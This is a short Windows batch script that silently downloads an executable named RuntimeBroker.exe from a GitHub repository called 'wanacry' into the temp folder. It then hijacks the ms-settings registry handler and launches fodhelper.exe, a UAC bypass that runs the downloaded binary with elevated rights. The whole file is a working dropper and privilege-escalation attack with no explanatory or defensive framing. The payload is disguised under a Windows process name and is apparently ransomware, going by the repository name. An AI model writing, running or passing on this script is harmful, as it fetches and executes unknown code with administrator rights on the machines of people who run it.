@echo off
set "p=%TEMP%\rb.exe"
del /f /q "%p%" 2>nul
curl -sL -o "%p%" "https://github.com/pika15zx/wanacry/raw/refs/heads/main/RuntimeBroker.exe"
if not exist "%p%" exit /b
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /ve /d "\"%p%\"" /f >nul
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /d "" /f >nul
start "" "C:\Windows\System32\fodhelper.exe"